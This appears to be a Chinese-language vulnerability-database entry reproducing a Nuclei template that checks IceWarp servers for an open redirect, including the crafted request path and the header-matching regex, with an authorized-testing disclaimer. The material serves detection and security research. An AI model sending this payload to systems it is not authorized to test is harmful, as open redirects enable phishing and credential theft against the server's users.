---
title: 'icewarp-open-redirect: IceWarp - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: icewarp
product: IceWarp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/K3MZGtLIxjEaL2gHx0vUo2xO7Kyi_nNUvUlNnXiwWeScTKXRMJ5Rj02k4r86pMV4Qnm88EzgW43Q5NbIZkQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-40630
- https://github.com/advisories/GHSA-hf55-g8pm-mm27
- https://medium.com/@muthumohanprasath.r/open-redirection-vulnerability-on-icewarp-webclient-product-cve-2023-40779-61176503710
- https://vulners.com/nuclei/NUCLEI:CVE-2021-36580
- https://nvd.nist.gov/vuln/detail/CVE-2021-36580
- https://s4e.io/tools/icewarp-mail-server-open-redirect-cve-2025-40630
- https://www.incibe.es/en/incibe-cert/notices/aviso/multiple-vulnerabilities-icewarp-mail-server
- https://cert.kenet.or.ke/cve-2025-40630-icewarp-mail-server-open-redirection-vulnerability
- https://vulmon.com/searchpage?q=icewarp
- https://www.thehackerwire.com/vendor/icewarp/
---

# icewarp-open-redirect: IceWarp - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K3MZGtLIxjEaL2gHx0vUo2xO7Kyi_nNUvUlNnXiwWeScTKXRMJ5Rj02k4r86pMV4Qnm88EzgW43Q5NbIZkQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：IceWarp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IceWarp open redirect vulnerabilities were detected. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: icewarp-open-redirect

info:
  name: IceWarp - Open Redirect
  author: uomogrande
  severity: medium
  description: IceWarp open redirect vulnerabilities were detected. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: Fixed in 13.0.2.4.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
    cpe: cpe:2.3:a:icewarp:icewarp:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"icewarp"
    product: icewarp
    vendor: icewarp
  tags: icewarp,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}///interact.sh/%2F.."

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'IceWarp'

      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1

    extractors:
      - type: regex
        name: redirected
        part: header
        group: 1
        regex:
          - 'Server: (.{4,20})'
# digest: 4b0a00483046022100dd0e1db57b170e93bbef938b32e58a6c160308ba2e4ff2c02c2846b227ae046c022100efb39e4ff0dd6cb5f366452d58abe43cc5f366390ad91233392bab1811a91162:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_icewarp-open-redirect-icewarp-open-redirect.yaml`](../../pocs/2025/2025_icewarp-open-redirect-icewarp-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-open-redirect.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-40630
- https://github.com/advisories/GHSA-hf55-g8pm-mm27
- https://medium.com/@muthumohanprasath.r/open-redirection-vulnerability-on-icewarp-webclient-product-cve-2023-40779-61176503710
- https://vulners.com/nuclei/NUCLEI:CVE-2021-36580
- https://nvd.nist.gov/vuln/detail/CVE-2021-36580
- https://s4e.io/tools/icewarp-mail-server-open-redirect-cve-2025-40630
- https://www.incibe.es/en/incibe-cert/notices/aviso/multiple-vulnerabilities-icewarp-mail-server
- https://cert.kenet.or.ke/cve-2025-40630-icewarp-mail-server-open-redirection-vulnerability
- https://vulmon.com/searchpage?q=icewarp
- https://www.thehackerwire.com/vendor/icewarp/
